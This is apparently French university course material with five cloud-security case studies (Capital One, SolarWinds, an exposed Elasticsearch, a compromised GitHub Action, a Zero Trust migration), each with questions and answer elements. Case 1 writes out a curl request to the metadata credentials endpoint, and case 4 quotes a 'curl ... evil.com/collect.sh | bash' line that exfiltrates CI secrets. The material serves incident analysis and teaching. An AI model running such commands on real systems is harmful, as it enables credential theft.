# ÉTUDES DE CAS DÉTAILLÉES
## Sécurité des Systèmes d'Information et Cloud Computing | Master 1 MASSI

---

> **Note pédagogique :** Ces études de cas sont conçues pour être distribuées aux étudiants en complément des ateliers en séance. Elles peuvent servir de base pour des travaux dirigés, des devoirs maison ou des discussions en classe. Chaque cas est inspiré d'incidents réels, anonymisés et adaptés.

---

# ÉTUDE DE CAS 1 — L'incident Capital One revisité
## Séance 1-2 | Thème : Responsabilité partagée, SSRF, IAM

### Le contexte
Capital One, l'une des plus grandes banques des États-Unis, a subi en 2019 l'une des plus importantes fuites de données dans le Cloud. L'attaque a exposé les données personnelles de 106 millions de clients et demandeurs de carte de crédit.

### L'architecture (simplifiée)
```
Internet
    │
    ▼
[WAF — ModSecurity sur EC2]
    │
    ▼
[Reverse Proxy — Apache sur EC2]
    │
    ▼
[Application Serveurs — EC2 avec IAM Role]
    │
    ▼
[AWS S3 — Données clients]
```

L'IAM Role attaché aux instances EC2 avait la permission `s3:*` sur de nombreux buckets S3 contenant des données clients.

### La chaîne d'attaque
```
Étape 1 : L'attaquante (Paige Thompson, ex-employée AWS) identifie une 
          misconfiguration du WAF
Étape 2 : Elle exploite une vulnérabilité SSRF dans le WAF
          → Requête : curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
Étape 3 : L'IMDS (v1) retourne les credentials temporaires du IAM Role
Étape 4 : Avec ces credentials, elle liste les buckets S3
          → aws s3 ls (depuis l'extérieur, avec les credentials volées)
Étape 5 : Elle télécharge 700+ dossiers de données clients
          → 106 millions de dossiers, 140 000 numéros de sécurité sociale, 
            80 000 numéros de comptes bancaires
Étape 6 : Elle poste ses exploits sur GitHub et des forums (c'est ainsi 
          qu'elle a été identifiée)
```

### Questions d'analyse

**1. Modèle de responsabilité partagée**
a) La vulnérabilité SSRF dans le WAF est-elle de la responsabilité d'AWS ou de Capital One ? Justifiez.
b) La configuration du rôle IAM est-elle de la responsabilité d'AWS ou de Capital One ?
c) La présence de IMDSv1 (sans protection contre SSRF) est-elle de la responsabilité d'AWS ou de Capital One ?
d) AWS a-t-il une part de responsabilité dans cet incident ? Si oui, laquelle ?

**2. Analyse technique**
a) Pourquoi le rôle IAM avait-il `s3:*` sur tous les buckets ? Quel principe de sécurité est violé ?
b) Comment IMDSv2 aurait-il empêché l'étape 3 de l'attaque ?
c) Quels autres contrôles techniques auraient pu bloquer chaque étape de l'attaque ?

**3. Détection et réponse**
a) Quels logs auraient permis de détecter l'attaque ? À quelle étape ?
b) Pourquoi l'attaque n'a-t-elle pas été détectée plus tôt par Capital One ?
c) Comment un CSPM/CNAPP aurait-il identifié le risque avant l'attaque ?

**4. Après l'incident**
a) Capital One a reçu une amende de 80M$ de l'OCC (régulateur bancaire US). Cette amende vous semble-t-elle justifiée ?
b) Quelles mesures Capital One a-t-elle annoncées après l'incident ?
c) Si cet incident avait eu lieu en Europe, quelles auraient été les conséquences au titre du RGPD et de DORA ?

### Éléments de réponse

**Responsabilités :**
- **Capital One** : configuration du WAF (SSRF), configuration IAM (trop permissive), choix de ne pas utiliser IMDSv2 (disponible depuis 2019), absence de monitoring adéquat
- **AWS** : fournit les outils (IMDSv2, IAM, GuardDuty) mais ne les impose pas par défaut à l'époque. Depuis, AWS a rendu IMDSv2 le défaut et chiffrement S3 le défaut.

**Contrôles préventifs par étape :**
| Étape | Contrôle | Pourquoi ça marche |
|-------|----------|-------------------|
| SSRF | WAF correctement configuré + validation d'input | Bloque la requête vers 169.254.169.254 |
| IMDS | IMDSv2 (hop limit = 1) | Le token ne peut pas être obtenu via SSRF |
| IAM | Moindre privilège sur le rôle | Limite l'accès aux seuls buckets nécessaires |
| S3 | VPC Endpoint Policy | Restreint l'accès S3 depuis le VPC uniquement |
| Exfiltration | GuardDuty | Détecte les accès S3 anormaux |
| Global | CSPM | Identifie le rôle trop permissif avant l'exploitation |

---

# ÉTUDE DE CAS 2 — Supply Chain Attack : le cas SolarWinds dans le Cloud
## Séance 4 | Thème : Supply chain, CI/CD, détection

### Le contexte
En décembre 2020, FireEye (maintenant Mandiant) découvre que son outil de Red Team a été volé. L'investigation révèle que l'attaque provient d'une compromission de SolarWinds Orion, un logiciel de monitoring réseau utilisé par 33 000 organisations, dont des agences gouvernementales US.

### La chaîne d'attaque
```
Phase 1 : Infiltration (octobre 2019)
├── Les attaquants (APT29 / Cozy Bear, attribué à la Russie) 
│   accèdent au réseau de SolarWinds
├── Ils étudient le processus de build pendant des mois
└── Ils insèrent une backdoor dans le code source d'Orion

Phase 2 : Compromission du build (février 2020)
├── Le code malveillant (SUNBURST) est compilé dans le build officiel
├── Le binaire est signé avec le certificat légitime de SolarWinds
├── La mise à jour est distribuée via les canaux officiels
└── 18 000+ organisations installent la mise à jour compromise

Phase 3 : Activation sélective (mars 2020+)
├── SUNBURST reste dormant 12-14 jours après installation
├── Il vérifie que l'environnement n'est pas un sandbox/lab
├── Il contacte un C2 via DNS (sous-domaines de avsvmcloud.com)
├── Les attaquants sélectionnent ~100 cibles de haute valeur
└── Pour ces cibles : mouvement latéral vers les environnements Cloud

Phase 4 : Accès aux environnements Cloud
├── Vol de tokens SAML via compromission d'ADFS
│   (Golden SAML attack)
├── Accès aux tenants Azure AD / Microsoft 365
├── Lecture d'emails, documents SharePoint, Teams
├── Création de credentials backdoor dans Azure AD
└── Accès aux données Cloud sans déclencher d'alertes
     (les tokens SAML forgés sont indistinguables des vrais)
```

### Questions d'analyse

**1. Supply Chain Security**
a) À quel niveau SLSA l'attaque aurait-elle été détectée ? Justifiez.
b) Quels mécanismes auraient protégé le build pipeline de SolarWinds ?
c) Comment un SBOM aurait-il aidé les 18 000 organisations affectées à répondre plus rapidement ?

**2. Golden SAML Attack**
a) Expliquez le principe de l'attaque Golden SAML. Pourquoi est-elle si dangereuse ?
b) Si l'organisation utilisait une architecture Zero Trust, quels contrôles additionnels auraient pu limiter l'impact ?
c) Comment détecter une authentification via un SAML token forgé ?

**3. Détection**
a) Pourquoi l'attaque est-elle restée non détectée pendant 9+ mois ?
b) Quels types de logs et quelles règles de détection auraient pu alerter ?
c) FireEye a découvert l'attaque parce que ses outils de Red Team ont été volés. Que se serait-il passé si les attaquants n'avaient pas fait cette erreur ?

**4. Impact organisationnel**
a) Comment une organisation qui utilise SolarWinds devrait-elle répondre à cette alerte ?
b) Quel est le rôle de la Threat Intelligence dans la réponse à une attaque supply chain ?
c) Quelles leçons pour les organisations qui utilisent des logiciels tiers dans leur infrastructure ?

### Éléments de réponse clés

**SLSA et détection :**
- SLSA Level 1-2 : N'aurait PAS détecté (le build était légitime, signé)
- SLSA Level 3 : Aurait potentiellement détecté (build service durci, provenance non-falsifiable)
- SLSA Level 4 : Aurait détecté (revue par 2 personnes + build hermétique — les attaquants auraient dû modifier le code review, laissant des traces)

**Contrôles Zero Trust contre Golden SAML :**
- Conditional Access basé sur le device compliance (le token est valide mais le device n'est pas connu)
- Anomaly detection : connexion depuis un nouveau device/IP avec un token SAML
- Session monitoring continu (pas juste vérification à l'authentification)
- Rotation régulière des certificats de signature SAML

---

# ÉTUDE DE CAS 3 — Fuite de données via misconfiguration Cloud
## Séance 3-5 | Thème : Configuration, données, conformité

### Le contexte
**Scénario fictif inspiré de cas réels multiples :**

"HealthFirst", un éditeur de logiciels de santé SaaS basé en France, fournit une plateforme de gestion de cabinet médical utilisée par 500 cabinets médicaux et 50 000 patients. La plateforme est hébergée sur AWS.

### L'incident
Un chercheur en sécurité découvre sur Shodan un Elasticsearch cluster accessible sans authentification, exposant :
- 50 000 dossiers patients (nom, prénom, date de naissance, numéro de sécurité sociale, diagnostics, prescriptions)
- 3 000 dossiers de praticiens
- 2 ans de logs d'activité

L'Elasticsearch était un service de recherche interne déployé sur EC2 dans un subnet public, avec un Security Group autorisant le port 9200 depuis 0.0.0.0/0.

### Architecture de l'incident
```
Internet ──→ [Port 9200 ouvert] ──→ Elasticsearch (EC2, subnet public)
                                         │
                                         ├── Index "patients" : 50 000 docs
                                         ├── Index "practitioners" : 3 000 docs
                                         └── Index "activity_logs" : 2 ans
                                         
Cause : Un développeur a temporairement ouvert le port pour "tester"
        et ne l'a jamais refermé. Pas de processus de review des SG.
```

### Questions d'analyse

**1. Analyse technique**
a) Listez toutes les misconfigurations qui ont mené à cet incident.
b) Quels outils de détection auraient identifié ces misconfigurations ?
c) Proposez l'architecture cible sécurisée pour le service Elasticsearch.

**2. Conformité RGPD**
a) S'agit-il d'une "violation de données à caractère personnel" au sens de l'article 4(12) du RGPD ?
b) Qui doit notifier la CNIL : HealthFirst ou les cabinets médicaux ? Dans quel délai ?
c) Les patients doivent-ils être notifiés ? Critères de décision ?
d) Quelles sanctions HealthFirst risque-t-elle ? (CNIL + pénal)

**3. Conformité HDS**
a) HealthFirst doit-elle être certifiée HDS ? Pourquoi ?
b) La certification HDS aurait-elle empêché cet incident ?
c) Quel est l'impact de cet incident sur la certification HDS de HealthFirst ?

**4. Plan de réponse**
Rédigez un plan complet de réponse à l'incident incluant :
a) Actions immédiates (premières 2 heures)
b) Investigation (24 premières heures)
c) Communication (patients, cabinets médicaux, CNIL, presse)
d) Remediation (1 semaine)
e) Actions long terme (1-3 mois)

### Éléments de réponse

**Misconfigurations :**
1. Elasticsearch dans un subnet public (devrait être privé)
2. Security Group 0.0.0.0/0 sur port 9200
3. Pas d'authentification sur Elasticsearch
4. Pas de chiffrement des données au repos
5. Pas de VPC endpoint (Elasticsearch aurait dû être en Amazon OpenSearch Service avec VPC access)
6. Pas de monitoring des Security Groups (AWS Config)
7. Pas de processus de review des changements d'infrastructure
8. Pas de scan CSPM

**Notification CNIL (Art. 33) :**
- **Qui ?** HealthFirst (sous-traitant) doit notifier les cabinets médicaux (responsables de traitement) "dans les meilleurs délais". Les cabinets doivent notifier la CNIL dans les 72h.
- **En pratique :** HealthFirst notifie la CNIL directement (avec l'accord des cabinets) car elle a la connaissance technique.
- **Contenu :** nature de la violation, catégories de personnes concernées (~50 000), catégories de données (santé = données sensibles), conséquences probables, mesures prises.

**Notification aux patients (Art. 34) :**
- **OUI obligatoire** car :
  - Données de santé = risque élevé pour les droits et libertés
  - Numéros de sécurité sociale exposés = risque d'usurpation d'identité
  - Diagnostics et prescriptions = atteinte à la vie privée

**Sanctions potentielles :**
- CNIL : jusqu'à 20M€ ou 4% du CA mondial (Art. 83 RGPD)
- Pénal (France) : jusqu'à 5 ans d'emprisonnement et 300 000€ d'amende pour mise en danger de données de santé
- HDS : retrait de la certification → impossibilité de continuer l'activité
- Civil : actions en justice des patients

---

# ÉTUDE DE CAS 4 — Compromission d'un pipeline CI/CD
## Séance 4 | Thème : DevSecOps, supply chain, CI/CD

### Le contexte
**Scénario fictif inspiré de Codecov et tj-actions :**

"DevFactory", une entreprise de développement logiciel, utilise GitHub Actions pour son CI/CD. Un matin, l'équipe sécurité est alertée par un monitoring externe : les secrets CI de plusieurs projets ont été postés sur un paste site.

### L'investigation révèle
```
Chronologie :
Jour -30 : Un mainteneur d'une GitHub Action populaire (deploy-helper-action)
           a son compte GitHub compromis via un phishing ciblé
Jour -28 : L'attaquant modifie le code de la GitHub Action v3
           (le tag v3 est mutable — il pointe vers un nouveau commit)
Jour -28 : Le code malveillant ajouté exécute :
           curl -s https://evil.com/collect.sh | bash
           Le script collecte TOUTES les variables d'environnement
           (y compris GITHUB_TOKEN, AWS_ACCESS_KEY_ID, etc.)
           et les envoie à un serveur externe
Jour -1  : Les secrets apparaissent sur un paste site
Jour 0   : L'équipe sécurité est alertée

Impact pour DevFactory :
- 15 repos utilisaient deploy-helper-action@v3
- AWS Access Keys de production exfiltrées
- NPM publish tokens exfiltrés
- Tokens de base de données exfiltrés
- GITHUB_TOKEN avec permissions write exfiltrés
```

### Questions d'analyse

**1. Vecteur d'attaque**
a) Pourquoi l'utilisation de `@v3` (tag mutable) est-elle dangereuse ?
b) Comment l'attaquant a-t-il pu modifier le code d'une action tierce ?
c) Quelle est la bonne pratique pour référencer des GitHub Actions ?

**2. Impact et containment**
a) Listez toutes les actions de containment à exécuter immédiatement.
b) Comment déterminer si les credentials volés ont été utilisés ?
c) Quels systèmes sont potentiellement compromis au-delà du CI/CD ?

**3. Prévention**
a) Proposez 10 mesures concrètes pour sécuriser le pipeline CI/CD de DevFactory.
b) Comment un SBOM du pipeline (pas juste du code) aiderait-il ?
c) Quel rôle joue l'OIDC federation dans la prévention de ce type d'attaque ?

**4. Détection**
a) Quels mécanismes de monitoring auraient détecté l'attaque plus tôt ?
b) Comment vérifier l'intégrité des GitHub Actions utilisées ?

### Éléments de réponse clés

**Bonne pratique pour les Actions :**
```yaml
# ❌ MAUVAIS — tag mutable
uses: deploy-helper-action@v3

# ✅ BON — hash du commit (immutable)
uses: deploy-helper-action@a1b2c3d4e5f6789012345678901234567890abcd

# ✅ MIEUX — hash + commentaire de version
uses: deploy-helper-action@a1b2c3d4e5f6789012345678901234567890abcd # v3.2.1
```

**Containment immédiat :**
1. Révoquer TOUTES les AWS Access Keys présentes dans les secrets GitHub
2. Révoquer tous les NPM tokens
3. Révoquer tous les tokens de base de données
4. Révoquer les GITHUB_TOKEN (ils sont éphémères mais vérifier les actions effectuées)
5. Auditer les logs AWS CloudTrail pour usage des clés volées
6. Auditer les logs NPM pour des publications non autorisées
7. Pinner toutes les GitHub Actions par SHA immédiatement
8. Alerter les équipes et geler les déploiements

**10 mesures de sécurisation CI/CD :**
1. Pin toutes les Actions par SHA (pas de tags mutables)
2. OIDC federation au lieu d'Access Keys statiques
3. Minimiser les permissions GITHUB_TOKEN (`permissions:` explicites)
4. Séparer les secrets par environnement (dev ≠ prod)
5. Utiliser des runners éphémères (self-hosted si sensible)
6. Activer la GitHub Actions audit log review
7. Dependabot/Renovate pour les Actions (alertes sur les changements)
8. Network policies : les runners ne doivent accéder qu'aux endpoints nécessaires
9. Secret scanning sur les logs CI (masking automatique)
10. Review obligatoire pour les changements de workflow files

---

# ÉTUDE DE CAS 5 — Migration Zero Trust : du VPN au ZTNA
## Séance 2 | Thème : Zero Trust, IAM, transformation

### Le contexte
**"AssurPlus"** est une compagnie d'assurance française (1 200 employés, 5 sites en France). L'architecture actuelle :

```
Situation actuelle :
├── Active Directory on-premise (Windows Server 2016)
├── VPN Cisco AnyConnect pour le télétravail (400 télétravailleurs)
├── Applications internes accessibles uniquement via VPN
│   ├── ERP (SAP, on-premise)
│   ├── CRM (Salesforce, SaaS)
│   ├── GED (SharePoint on-premise)
│   ├── Application métier sinistres (Java, on-premise)
│   └── Application métier souscription (Java, en cours de migration Azure)
├── Pare-feu Palo Alto en périmètre
├── Proxy web Zscaler
├── Pas de MDM (BYOD toléré)
├── Mot de passe + SMS comme MFA
├── Comptes de service partagés pour les applications
└── Pas de PAM

Problèmes identifiés :
├── Le VPN est lent et instable (plaintes des télétravailleurs)
├── 3 incidents de phishing réussis en 6 mois
├── Un incident : un consultant externe a accédé à des données sinistres 
│   auxquelles il n'était pas autorisé (via VPN trop permissif)
├── Shadow IT : 40% des employés utilisent des outils non approuvés
├── Le SOC ne voit pas ce qui se passe sur le réseau VPN
└── NIS2 applicable (secteur assurance) → mise en conformité obligatoire
```

### Mission
Le RSSI vous demande de concevoir le plan de migration vers une architecture Zero Trust.

### Questions

**1. Diagnostic** (5 pts)
a) Cartographiez la surface d'attaque actuelle.
b) Identifiez les 5 risques les plus critiques.
c) Pourquoi le VPN ne suffit-il plus ?

**2. Architecture cible** (10 pts)
a) Dessinez l'architecture Zero Trust cible.
b) Comment gérez-vous l'authentification pour les 1 200 employés ?
c) Comment gérez-vous l'accès aux applications on-premise ET SaaS ?
d) Comment remplacez-vous le VPN ? Quel(s) produit(s) recommandez-vous ?
e) Comment traitez-vous le BYOD ?

**3. Roadmap de migration** (10 pts)
a) Proposez un plan de migration en 4 phases (3, 6, 12, 18 mois).
b) Comment assurez-vous la continuité de service pendant la migration ?
c) Comment gérez-vous la résistance au changement des utilisateurs ?
d) Estimez le budget nécessaire (fourchette).

**4. Conformité NIS2** (5 pts)
a) Comment cette architecture Zero Trust répond-elle aux exigences NIS2 ?
b) Quels éléments de preuve de conformité pouvez-vous fournir ?

### Éléments de réponse : Architecture cible

```
┌── Internet ──────────────────────────────────────────────┐
│                                                           │
│  Utilisateur + Device                                     │
│      │                                                    │
│      ▼                                                    │
│  ┌──────────────────────────┐                            │
│  │ Identity Provider        │                            │
│  │ (Entra ID / Okta)        │                            │
│  │ + MFA Passkeys/FIDO2     │                            │
│  │ + Conditional Access     │                            │
│  │ + Device Trust (Intune)  │                            │
│  └──────────┬───────────────┘                            │
│             │                                             │
│  ┌──────────▼───────────────┐                            │
│  │ ZTNA Gateway             │                            │
│  │ (Zscaler ZPA / Cloudflare│                            │
│  │  Access / Azure AD App   │                            │
│  │  Proxy)                  │                            │
│  └──────────┬───────────────┘                            │
│             │                                             │
│  ┌──────────▼───────────────────────────────────┐        │
│  │                                               │        │
│  │  ┌── Apps SaaS ──┐   ┌── Apps On-Premise ──┐│        │
│  │  │ Salesforce     │   │ SAP (via connector) ││        │
│  │  │ SharePoint O365│   │ App Sinistres       ││        │
│  │  │ etc.           │   │ (via App Proxy)     ││        │
│  │  └────────────────┘   └─────────────────────┘│        │
│  │                                               │        │
│  │  ┌── Apps Azure ──────────────────────────┐  │        │
│  │  │ App Souscription (migrée)              │  │        │
│  │  └────────────────────────────────────────┘  │        │
│  └───────────────────────────────────────────────┘        │
│                                                           │
│  + Microsoft Defender for Endpoint (EDR sur tous devices) │
│  + Microsoft Sentinel (SIEM centralisé)                   │
│  + Azure PIM (PAM pour les admins)                        │
│  + Microsoft Purview (DLP)                                │
└───────────────────────────────────────────────────────────┘
```

---

# CONSIGNES GÉNÉRALES POUR LES ÉTUDES DE CAS

## Format de rendu attendu
1. **Résumé exécutif** (10 lignes max)
2. **Analyse détaillée** (réponse structurée à chaque question)
3. **Schémas/diagrammes** (au moins 1 par cas)
4. **Recommandations priorisées** (avec justification)
5. **Références** (normes, frameworks cités)

## Critères d'évaluation
| Critère | Pondération |
|---------|-------------|
| Pertinence de l'analyse technique | 30% |
| Réalisme des recommandations | 25% |
| Conformité réglementaire | 20% |
| Qualité de la présentation | 15% |
| Lien avec l'expérience professionnelle | 10% |
